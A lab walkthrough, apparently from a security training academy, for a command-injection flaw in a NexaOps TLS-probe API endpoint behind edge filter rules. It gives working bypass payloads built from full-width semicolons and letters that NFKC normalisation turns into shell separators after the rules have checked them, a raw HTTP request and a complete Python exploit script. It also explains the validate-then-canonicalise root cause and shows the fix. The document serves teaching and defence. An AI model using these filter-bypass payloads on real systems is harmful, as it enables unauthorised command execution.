# Walkthrough — Automation API: a TLS probe behind normalising edge rules

**Account:** `marcus.chen` (Operator) · **API:** REST, `http://127.0.0.1:8480/api/v2` · **Worker:** `tls-api-01`
(Debian, `/bin/sh` = dash) · **Level:** Very Hard — layered defences (a WAF-style rule set: separators,
whitespace, command names after quote removal, a length limit) and a quirk to identify first (Unicode NFKC
normalisation applied *after* the rules).

## 1. Get a key and read the operation

1. Sign in to NexaOps as `marcus.chen`, open **My account → API access** (or **Developers**) and copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   curl -s $NX/api/openapi.json | python3 -c 'import json,sys; print(json.dumps(json.load(sys.stdin)["paths"]["/v2/network/tls-probe"], indent=1))'
   ```

2. `POST /v2/network/tls-probe` takes `{"host", "port"}` and returns the probe's output. Its description mentions
   two things worth noting: requests pass the **edge rule set** (`403 request_blocked`), and internationalised host
   names "may be sent in any Unicode form; they are normalised (NFKC, lower case) and the reply shows the name that
   was probed".

3. Use it normally — `gateway` is the NexaOps gateway, listening on 8480:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"host": "gateway", "port": 8480}' $NX/api/v2/network/tls-probe
   ```

   `"reachable": true` and the raw netcat line `Connection to gateway (…) 8480 port [tcp/*] succeeded!`: the output
   is shown, so a command that runs will show its output too.

## 2. Map the rule set

4. Every refusal names its rule. Try the usual separators and words:

   | `host` sent | Answer |
   |---|---|
   | `gateway;whoami` | `403` · `rule NX-932110: Unix command separator, substitution or redirection in host` |
   | `$(whoami)`, backticks, a pipe, `a&&b`, `a>b`, a newline | `403` · NX-932110 |
   | `gate way` (also a tab, or U+3000) | `403` · `rule NX-932105: whitespace in host` |
   | `whoami`, `WhoAmI`, `who'ami`, `w"h"o\ami` | `403` · `rule NX-932160: Unix command name in host` |
   | 41 characters | `403` · `rule NX-920300: host is longer than 40 characters` |

   The word rule removes quotes, backslashes and carets and lower-cases the value before it matches (like the
   `cmdLine` transformation of common WAF rule sets), so splitting `whoami` with quotes is caught. Without a
   separator, newline, substitution or space there is no way to start a second command — in ASCII.

## 3. Fingerprint the normalisation

5. Send the host written with **full-width** letters (U+FF41 … U+FF5A, what an East Asian keyboard produces):

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"host": "ｇａｔｅｗａｙ", "port": 8480}' $NX/api/v2/network/tls-probe
   ```

   It is not blocked, the reply says `"host": "gateway"` and the probe succeeded. NexaOps turned the full-width
   letters into ASCII — Unicode **NFKC** (compatibility) normalisation — *after* the rules looked at the request:
   the rules saw `ｇａｔｅｗａｙ`, the probe got `gateway`.

6. NFKC maps every full-width ASCII form to its ASCII character, punctuation included: `；` (U+FF1B) becomes `;`,
   `＄` becomes `$`, `（` becomes `(`. None of them is in the rule set's lists.

## 4. Execute the objective

7. Write the separator **and** the command name in full-width form, and end with another separator so that the
   port does not become `whoami`'s operand (the worker runs `nc -vz -w 2 {host} {port} 2>&1`):

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"host": "ｇａｔｅｗａｙ；ｗｈｏａｍｉ；", "port": 8480}' $NX/api/v2/network/tls-probe
   ```

   The rules see 15 non-ASCII characters and pass them; NexaOps normalises them to `gateway;whoami;`; dash runs
   `nc -vz -w 2 gateway;whoami; 8480 2>&1`. `output` holds `svc-agent` (and the errors of the two broken halves,
   `nc: missing port number` and `8480: not found`). With JSON escapes the same body is
   `{"host": "ｇａｔｅｗａｙ；ｗｈｏａｍｉ；", "port": 8480}`.

   ASCII command names also pass if you only make the separators full-width and break the word for the rule but
   not for the shell (`gateway；who$@ami；` — `$@` is empty in dash): the separator is what needs the quirk.

The same request as raw HTTP:

```http
POST /api/v2/network/tls-probe HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"host": "ｇａｔｅｗａｙ；ｗｈｏａｍｉ；", "port": 8480}
```

## Why it works

The edge rule set validates the raw value, then `normalise_host()` canonicalises it: validate, then canonicalise
(CWE-180). Canonicalisation can only be safe before validation. NFKC is a legitimate step for international host
names, but it creates ASCII metacharacters from characters no rule considers dangerous. The worker never checks:
it trusts "the edge rules".

## How completion is detected

`whoami` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks
the lab solved when `tls-api-01` reports a `whoami` execution inside a `tls.probe` operation in vulnerable mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `{"host": "ｇａｔｅｗａｙ", "port": 8480}` still probes `gateway`.
3. The full-width payload now gets `400` · `host must be a host name or IP address.`

## Why the fix works

```python
host = require_host(host, HOST_MESSAGE)          # the normalised value: IP address or RFC 1123 host name
res = ctx.run(["nc", "-vz", "-w", "2", "--", host, str(port)], timeout=10, merge_stderr=True)
```

The worker checks the value it is about to use, after every transformation, with an allowlist, and netcat gets it
as one argument. Rule sets in front of an application are defence in depth; the application still validates.

## Solution script

`solve.py` (Python 3, standard library only) does every step above: it signs in, shows the ASCII payload blocked,
fingerprints the normalisation and sends the full-width payload. Run it with `python3 solve.py --url
http://127.0.0.1:8480`.

```python
#!/usr/bin/env python3
"""Lab 39 solution: a TLS probe behind normalising edge rules (Python 3 standard library only).

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen, copies the API key from My account, shows that the edge rules block ASCII separators and
command names, fingerprints the NFKC normalisation NexaOps applies after the rules, then sends a full-width
semicolon and full-width letters so that tls-api-01 runs whoami. Exits 0 when whoami's output comes back.
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request


def sign_in(base, username, password):
    """Sign in through the NexaOps login page and return the user's API key (My account)."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(base + "/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
    form = {"username": username, "password": password, "csrf_token": next(g for g in token.groups() if g)}
    opener.open(base + "/login", urllib.parse.urlencode(form).encode(), timeout=30)
    account = opener.open(base + "/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        sys.exit(f"could not sign in as {username}")
    return key.group(1)


def call(base, key, method, path, body=None):
    data = json.dumps(body).encode() if body is not None else None
    request = urllib.request.Request(base + path, data=data, method=method,
                                     headers={"Authorization": f"Bearer {key}", "Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as exc:
        return exc.code, json.loads(exc.read() or b"{}")


def full_width(text):
    """ASCII letters and ; written with their full-width forms (U+FF01 to U+FF5E)."""
    return "".join(chr(ord(c) + 0xFEE0) if "!" <= c <= "~" else c for c in text)


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps address (the NexaOps port)")
    args = parser.parse_args()
    base = args.url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    probe = "/api/v2/network/tls-probe"

    status, body = call(base, key, "POST", probe, {"host": "gateway;whoami;", "port": 8480})
    print(f"[1] ASCII payload: {status} {body.get('error', {}).get('details')}")
    if status != 403:
        sys.exit("expected the edge rule set to block an ASCII separator")

    status, body = call(base, key, "POST", probe, {"host": full_width("gateway"), "port": 8480})
    print(f"[2] full-width host {full_width('gateway')!r}: {status}, probed host {body.get('host')!r}")
    if status != 200 or body.get("host") != "gateway":
        sys.exit("the host is not normalised after the rules")

    payload = full_width("gateway;whoami;")
    status, body = call(base, key, "POST", probe, {"host": payload, "port": 8480})
    print(f"[3] payload {payload!r} ({len(payload)} characters): {status}")
    if status != 200:
        sys.exit(f"the probe refused the payload: {body.get('error', {}).get('message')}")
    for line in body.get("output", []):
        print("    " + line)
    user = next((line for line in body.get("output", []) if re.fullmatch(r"[a-z_][a-z0-9_-]{0,31}", line)), None)
    if not user:
        sys.exit("whoami did not run")
    print(f"whoami ran on {body.get('probe')} as {user}")


if __name__ == "__main__":
    main()
```
